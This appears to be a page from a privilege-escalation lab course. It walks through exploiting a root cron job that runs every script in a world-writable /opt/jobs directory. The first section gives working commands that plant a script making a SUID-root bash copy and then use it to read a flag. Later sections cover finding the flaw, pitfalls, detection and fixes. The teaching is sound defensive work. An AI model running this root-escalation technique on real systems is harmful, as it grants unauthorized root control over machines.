# C02 · Station C — Writable Drop Directory · ★★☆☆

> **Chapter:** [[Chapter-02-Overview]] · **Next:** [[C02-Station-D-Cron-PATH-Hijack]]
> **Host:** `hollow-backup-01` (`target-cron`) · **Target:** `/opt/jobs/` (drop dir a root cron sweeps, mode `0777`)
> **The bug:** a root cron runs every `*.sh` in `/opt/jobs/`, and the directory is world-writable — drop a new script and root runs it.

You never edit a locked file here; you add a sibling next to one. Directory write is the permission to *create* entries, not to edit the files already there.

---

## 1. Exploit — do this first

```bash
labuser1@target-cron:~$ cat > /opt/jobs/zz-pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
labuser1@target-cron:~$ chmod +x /opt/jobs/zz-pwn.sh
labuser1@target-cron:~$ sleep 65                       # run-jobs.sh loops over /opt/jobs/*.sh as root
labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

| Token | What it does |
|---|---|
| `cat > FILE <<'EOF'` | heredoc; the quoted `'EOF'` keeps `$` and backticks literal in the body |
| name `zz-pwn.sh` | `*.sh` sorts alphabetically, so `zz-` runs after `00-heartbeat.sh` and logs look normal |
| `cp … && chmod 6777` | root's sweep runs this line, so the SUID bash copy is **root-owned** |
| `chmod +x` | hygiene only — the runner uses `/bin/bash "$s"`, which doesn't need the execute bit |
| `/tmp/rootbash -p` | `-p` keeps `euid=0` |

---

## 2. How you find it

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-jobs
* * * * * root /usr/local/sbin/run-jobs.sh
labuser1@target-cron:~$ cat /usr/local/sbin/run-jobs.sh
#!/bin/bash
# run every maintenance job in the drop dir, as root
for s in /opt/jobs/*.sh; do [ -r "$s" ] && /bin/bash "$s"; done
labuser1@target-cron:~$ ls -ld /opt/jobs
drwxrwxrwx 2 root root 4096 ... /opt/jobs
```

Schedule and runner are both root-owned (`0644` / `0755`) — locked. But the runner's glob reaches into `/opt/jobs`, and `ls -ld` (the `-d` shows the directory *itself*, not its contents) reports `drwxrwxrwx` = `0777`: group and other can create entries here. The lone `00-heartbeat.sh` inside is `0755 root:root` — unmodifiable, and it doesn't matter, because you add your own.

---

## 3. Why it works

The trust boundary is the **directory**, not the files in it. `0777` lets you add entries, and the glob `/opt/jobs/*.sh` is re-evaluated on every tick — so whatever matches `*.sh` *now* runs as root now.

---

## 4. Pitfalls

- **Trying to edit `00-heartbeat.sh`.** `echo … >> /opt/jobs/00-heartbeat.sh` returns `Permission denied` — the file is root `0755`. Directory write ≠ file write; always create a *new* file.
- **Unquoted heredoc.** `<<EOF` expands `$PATH` / `$(…)` in the body before it lands. Use `<<'EOF'`.
- **The job re-fires every tick.** `zz-pwn.sh` runs every minute until removed — delete it from your root shell (`rm /opt/jobs/zz-pwn.sh`).
- **Standard rootbash gotchas** — sticky `/tmp`, `-p` required — carry over from [[C02-Station-A-Writable-Cron-Script]].

---

## 5. Detect & fix

- **Detect:** sweep for world-writable directories, then flag any that a root job iterates or executes (`for x in dir/*`, `run-parts`). Recipes in [[Blue-Team-Playbook]].
- **Fix:** `chown root:root /opt/jobs && chmod 0755 /opt/jobs`; if users must submit jobs, land them in a staging area a root vetting step copies from — never execute a user-writable directory. More in [[Blue-Team-Playbook]].

---

## 6. What you learned

- **Directory write ≠ file write.** For a glob-then-execute pattern, "add a file" is all it takes. The same shape ships in every OS drop dir: `/etc/cron.hourly/`, `/etc/sudoers.d/`, `/etc/profile.d/`, `/etc/ld.so.conf.d/`.
- **"Locked script + writable input" is a bug family.** Station C is a twin of [[C02-Station-B-Writable-Sourced-Config]] (writable sourced config) and a cousin of [[C02-Station-D-Cron-PATH-Hijack]] (writable dir on `$PATH`). The outer script is always fine; the attacker goes after what it reaches for.
- **Same universal ending as [[C02-Station-A-Writable-Cron-Script]]** — plant, wait ≤60 s, `rootbash -p`.

> Next: [[C02-Station-D-Cron-PATH-Hijack]] · Related: [[C02-Station-B-Writable-Sourced-Config]] · [[Blue-Team-Playbook]]
